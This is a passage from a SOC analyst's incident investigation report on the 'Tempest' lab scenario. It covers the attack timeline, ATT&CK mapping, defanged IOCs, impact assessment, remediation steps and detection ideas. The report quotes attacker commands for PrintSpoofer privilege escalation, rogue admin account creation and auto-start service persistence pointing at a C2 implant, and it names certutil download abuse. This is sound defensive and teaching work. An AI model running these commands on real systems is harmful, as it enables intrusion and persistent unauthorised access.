            └─ Reverse SOCKS proxy established → allows internal network access

[~5:18 PM]       Attacker authenticates via WinRM using harvested credentials
            └─ wsmprovhost.exe spawned — WinRM session established (port 5985)

[~5:19 PM] Attacker downloads spf.exe (PrintSpoofer) + final.exe
            └─ Executes: spf.exe -c final.exe
            └─ PrintSpoofer abuses SeImpersonatePrivilege
            └─ final.exe launched under NT AUTHORITY\SYSTEM

[~5:20 PM]     final.exe connects to C2 at 167.71.199.191:8080
            └─ Attacker now has SYSTEM-level interactive shell

[~5:21 PM]  Attacker creates two new user accounts
            └─ Failed attempts (missing /add flag)
            └─ net user shion <password> /add  → EID 4720
            └─ net user shuna <password> /add  → EID 4720
            └─ net localgroup administrators /add shion → EID 4732

[~5:22 PM] Attacker registers TempestUpdate2 Windows service
            └─ sc.exe \\TEMPEST create TempestUpdate2 binpath=C:\ProgramData\final.exe start=auto
            └─ final.exe survives reboots as a SYSTEM-level auto-start service (T1543.003)
```

---

## 6. MITRE ATT&CK Mapping

| Tactic               | Technique ID   | Technique Name                                      | Evidence / Tool                               |
|----------------------|----------------|-----------------------------------------------------|-----------------------------------------------|
| Initial Access       | T1566.001      | Phishing: Spearphishing Attachment                  | `free_magicules.doc` from `phishteam[.]xyz`   |
| Execution            | T1203          | Exploitation for Client Execution (CVE-2022-30190)  | `WINWORD.exe` → `msdt.exe`                    |
| Execution            | T1059.001      | Command and Scripting Interpreter: PowerShell       | Encoded PowerShell payload in EID 1           |
| Persistence          | T1547.001      | Boot or Logon AutoStart: Startup Folder             | `update.zip` → Startup folder                 |
| Persistence          | T1543.003      | Create or Modify System Process: Windows Service    | `sc.exe` → `TempestUpdate2`                   |
| Defense Evasion      | T1218.003      | System Binary Proxy Execution: CMSTP / certutil     | `certutil -urlcache` to download first.exe    |
| Defense Evasion      | T1036          | Masquerading                                        | Service named `TempestUpdate2`                |
| Discovery            | T1046          | Network Service Scanning                            | Listening port enumeration (port 5985)        |
| Credential Access    | T1552.001      | Unsecured Credentials: Credentials in Files         | `automation.ps1` → password `infernotempest`  |
| Lateral Movement     | T1021.006      | Remote Services: Windows Remote Management (WinRM)  | `wsmprovhost.exe`, port 5985                  |
| Command & Control    | T1090.001      | Proxy: Internal Proxy                               | Chisel (`ch.exe`)                             |
| Command & Control    | T1071.001      | Application Layer Protocol: Web Protocols (HTTP)    | Port 80, Base64 GET requests                  |
| Privilege Escalation | T1134.001      | Access Token Manipulation: Token Impersonation      | PrintSpoofer (`spf.exe`)                      |
| Privilege Escalation | T1548          | Abuse Elevation Control Mechanism                   | `SeImpersonatePrivilege` abuse                |
| Impact               | T1136.001      | Create Account: Local Account                       | `shion`, `shuna`                              |

---

## 7. Indicators of Compromise (IOCs)

> **Note:** All domains are defanged with `[.]` notation. These IOCs are from a virtual environment and are for educational purposes only.

### Malicious Domains & IP Addresses

| Indicator Type | Value                      | Role                                         |
|----------------|----------------------------|----------------------------------------------|
| Domain         | `phishteam[.]xyz`          | Initial phishing / payload delivery server   |
| IP Address     | `167.71.199.191`           | Resolves `phishteam[.]xyz`; Chisel server    |
| Domain         | `resolvecyber[.]xyz`       | C2 server for `first.exe`                   |
| IP Address     | `167.71.222.162`           | Resolves `resolvecyber[.]xyz`               |

### Malicious Files & Hashes

| File Name          | SHA256 Hash                                                        | Role                                      |
|--------------------|--------------------------------------------------------------------|-------------------------------------------|
| `free_magicules.doc` | *(as captured from EID 15)*                                      | Initial lure document (CVE-2022-30190)    |
| `first.exe`        | `CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8` | Stage 2 C2 implant (Nim-compiled)         |
| `ch.exe`           | `8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451` | Chisel — reverse SOCKS proxy              |
| `spf.exe`          | `8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D` | PrintSpoofer — privilege escalation       |
| `final.exe`        | *(as captured from Timeline Explorer)*                             | SYSTEM-level C2 implant                   |

### Malicious URLs

| URL                                          | Purpose                              |
|----------------------------------------------|--------------------------------------|
| `http://phishteam[.]xyz/02dcf07/index[.]html`| Payload embedded in malicious doc    |
| `http://phishteam[.]xyz/02dcf07/update.zip`  | Stage 1 persistence payload          |
| `http://phishteam[.]xyz/02dcf07/first.exe`   | Stage 2 C2 implant download          |
| `http://resolvecyber[.]xyz/9ab62b5`          | C2 command-and-control endpoint      |

### Malicious Accounts & Credentials

| Item              | Value               |
|-------------------|---------------------|
| New Account       | `shion` (Admin)     |
| New Account       | `shuna`             |
| Harvested Password| `infernotempest`    |
| Sensitive File    | `automation.ps1`    |

### Persistence Artefacts

| Artefact                 | Location / Details                                                              |
|--------------------------|---------------------------------------------------------------------------------|
| Startup folder payload   | `C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\` |
| Windows Service          | `TempestUpdate2` — `C:\ProgramData\final.exe`, `start=auto`                    |

---

## 8. Impact Assessment

| Impact Category        | Assessment                                                                                       |
|------------------------|--------------------------------------------------------------------------------------------------|
| **Confidentiality**    | **HIGH** — Hardcoded credentials harvested (`automation.ps1`). Full file system access under SYSTEM. All data on the machine is exposed. |
| **Integrity**          | **HIGH** — Malicious files dropped across multiple locations. One rogue administrator accounts created. Windows service registry modified. |
| **Availability**       | **MEDIUM** — The machine's normal operation was not disrupted in this scenario, but the auto-start service and rogue accounts pose an ongoing threat. |
| **Scope**              | The compromise is limited to the **TEMPEST** workstation, but the SOCKS proxy (`ch.exe`) may have enabled lateral movement into other internal network segments accessible from this host. |
| **Data at Risk**       | Any credentials, files, or secrets stored on `TEMPEST` or accessible via the WinRM-authenticated session scope. |
| **Persistence Level**  | **HIGH** — Two independent persistence mechanisms (Startup folder + Windows Service) ensure the attacker regains access across reboots and user logouts. |

---

## 9. Recommended Response

### Immediate Containment

- **Isolate the machine** from the network immediately to prevent further C2 communication and lateral movement through the SOCKS proxy.
- **Block** attacker-controlled infrastructure at the perimeter firewall and DNS layer:
  - `phishteam[.]xyz` / `167.71.199.191`
  - `resolvecyber[.]xyz` / `167.71.222.162`
- **Disable and lock** the rogue accounts `shion` and `shuna` on `TEMPEST` and check if they were replicated across any domain controllers or other systems.
- **Reset** the password for `TEMPEST\benimaru` immediately, as the account credentials may have been observed or further leveraged.

### Eradication

- **Remove** all malicious files from their known locations:
  - `C:\Users\Public\Downloads\first.exe`
  - `C:\Users\benimaru\Downloads\ch.exe`
  - `C:\ProgramData\final.exe`
  - Startup folder payload
- **Delete** the `TempestUpdate2` Windows service: `sc.exe delete TempestUpdate2`
- **Delete** rogue local accounts: `shion`, `shuna`
- **Rotate all credentials** present in `automation.ps1` and any other scripts containing hardcoded secrets.
- **Scan** the internal network for any lateral connections originating from `167.71.199.191:8080` (Chisel tunnel) to identify any other machines that may have been accessed.

### Recovery

- **Rebuild** the `TEMPEST` machine from a known-good image or clean installation. Given the depth of compromise (SYSTEM-level access, service persistence, rogue accounts), re-imaging is strongly recommended over manual remediation.
- **Audit** all machines that `TEMPEST\benimaru` had network access to, particularly via WinRM (port 5985), to assess potential lateral movement.
- **Verify** the integrity of `automation.ps1` and any other scripts across the environment for hardcoded credentials. Migrate secrets to a secrets management solution (e.g., HashiCorp Vault, Windows Credential Manager).
- **Apply** Microsoft patch for CVE-2022-30190 if not already applied. Disable the MSDT URI handler as a workaround where patching is not immediately possible.

---

## 10. Lessons Learned

### Detection Opportunities

| Gap                              | Detection Opportunity                                                                                        |
|----------------------------------|--------------------------------------------------------------------------------------------------------------|
| CVE-2022-30190 (Follina)         | Alert on `WINWORD.exe` spawning `msdt.exe`. Sysmon EID 1 with ParentImage=WINWORD and Image=msdt.exe.       |
| `certutil` file download         | Alert on `certutil.exe` with `-urlcache` or `-split -f` arguments (LOLBIN abuse). Sysmon EID 1.             |
| Base64-encoded PowerShell        | Alert on PowerShell EID 4104 (Script Block Logging) or Sysmon EID 1 with `-encodedcommand` flag.            |
| Startup folder file creation     | Alert on Sysmon EID 11 (FileCreate) in `\Microsoft\Windows\Start Menu\Programs\Startup\`.                   |
| `SeImpersonatePrivilege` abuse   | Alert on new processes spawned by PrintSpoofer patterns; monitor token privilege assignments.                |
| `sc.exe` new service creation    | Alert on `sc.exe create` with `start=auto` and non-standard `binpath` locations (e.g., `C:\ProgramData\`). |
| New local admin account creation | Alert on Windows EID 4720 + EID 4732 in quick succession (new account immediately added to Admins group).  |
| Chisel / reverse proxy           | Alert on outbound connections to non-standard ports (8080) from known-good binaries' directories; baseline unusual new executables in `Downloads`. |

### Process & Control Improvements

1. **Harden email/web gateway:** Implement sandboxing and detonation for `.doc`/`.docx` attachments, particularly those downloaded via browsers.
2. **Disable MSDT URI handler** (`ms-msdt://`) via Group Policy until CVE-2022-30190 is fully patched across the environment.
3. **Eliminate hardcoded credentials:** Conduct a codebase and script audit to remove all plaintext credentials. Implement secrets management.
4. **Enable PowerShell Script Block Logging** (EID 4104) and **Module Logging** (EID 4103) across all endpoints for better visibility into encoded payloads.
5. **Restrict `certutil`** usage via AppLocker or WDAC policies, as it is frequently abused as a Living-off-the-Land Binary (LOLBIN).
6. **Network segmentation:** Restrict WinRM (port 5985) access to only authorised management hosts. Apply Windows Firewall rules or network ACLs.
7. **Endpoint Detection & Response (EDR):** Deploy an EDR solution capable of detecting LOLBIN abuse, process injection, and privilege escalation patterns in real time.

---

*Report prepared as part of the **SOC Level 1 Incident Investigation Portfolio** | Tempest*  
*All IOCs are defanged and sourced from a controlled virtual environment for educational purposes.*
